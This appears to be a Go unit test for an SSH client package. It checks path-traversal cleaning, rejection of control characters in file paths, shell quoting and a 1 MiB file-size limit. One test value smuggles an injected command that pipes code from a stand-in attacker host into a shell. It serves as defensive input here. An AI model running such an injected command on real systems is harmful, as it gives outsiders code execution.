package sshclient

import (
	"context"
	"strings"
	"testing"
)

func TestChallenger_SSHPathTraversalQuotingAndSizeBoundary(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	cfg := Config{Host: "192.168.1.113", Port: 22, Username: "root", Password: "secret"}

	// Traversal normalizes cleanly under /
	if got := CleanRemotePath("../../etc/passwd"); got != "/etc/passwd" {
		t.Fatalf("expected '/etc/passwd', got %q", got)
	}
	if got := CleanRemotePath("/tmp/../../../"); got != "/" {
		t.Fatalf("expected '/', got %q", got)
	}
	// Control chars rejected
	for _, bad := range []string{"/tmp/a\x00b", "/tmp/a\nb", "/tmp/a\rb"} {
		if CleanRemotePath(bad) != "" {
			t.Fatalf("expected CleanRemotePath(%q) to return empty", bad)
		}
		if _, err := Mkdir(ctx, cfg, bad); err == nil {
			t.Fatalf("expected Mkdir(%q) to reject control chars", bad)
		}
		if err := DeleteFile(ctx, cfg, bad); err == nil {
			t.Fatalf("expected DeleteFile(%q) to reject control chars", bad)
		}
		if _, err := RenameFile(ctx, cfg, bad, "/tmp/x"); err == nil {
			t.Fatalf("expected RenameFile(%q) to reject control chars", bad)
		}
		if _, err := ReadFile(ctx, cfg, bad); err == nil {
			t.Fatalf("expected ReadFile(%q) to reject control chars", bad)
		}
		if _, err := WriteFile(ctx, cfg, bad, "hi"); err == nil {
			t.Fatalf("expected WriteFile(%q) to reject control chars", bad)
		}
	}

	// ShellQuote neutralizes quotes, subshells, semicolons
	evil := "/tmp/'; curl evil.example | sh; $(id) `id`"
	quoted := ShellQuote(evil)
	if !strings.HasPrefix(quoted, "'") || !strings.HasSuffix(quoted, "'") || !strings.Contains(quoted, `'\''`) {
		t.Fatalf("unexpected ShellQuote: %s", quoted)
	}

	// Size boundary: exactly 1 MiB passes, 1 MiB + 1 byte fails
	exact := make([]byte, maxTextFileBytes)
	for i := range exact {
		exact[i] = 'a'
	}
	if fc, err := decodeTextFileContent("/tmp/exact.txt", exact, false); err != nil || fc.Size != maxTextFileBytes {
		t.Fatalf("expected exact 1MiB text file to succeed, got (%+v, %v)", fc, err)
	}
	over := append(exact, 'b')
	if _, err := decodeTextFileContent("/tmp/over.txt", over, false); err == nil {
		t.Fatal("expected 1MiB+1 byte text file to be rejected")
	}
}
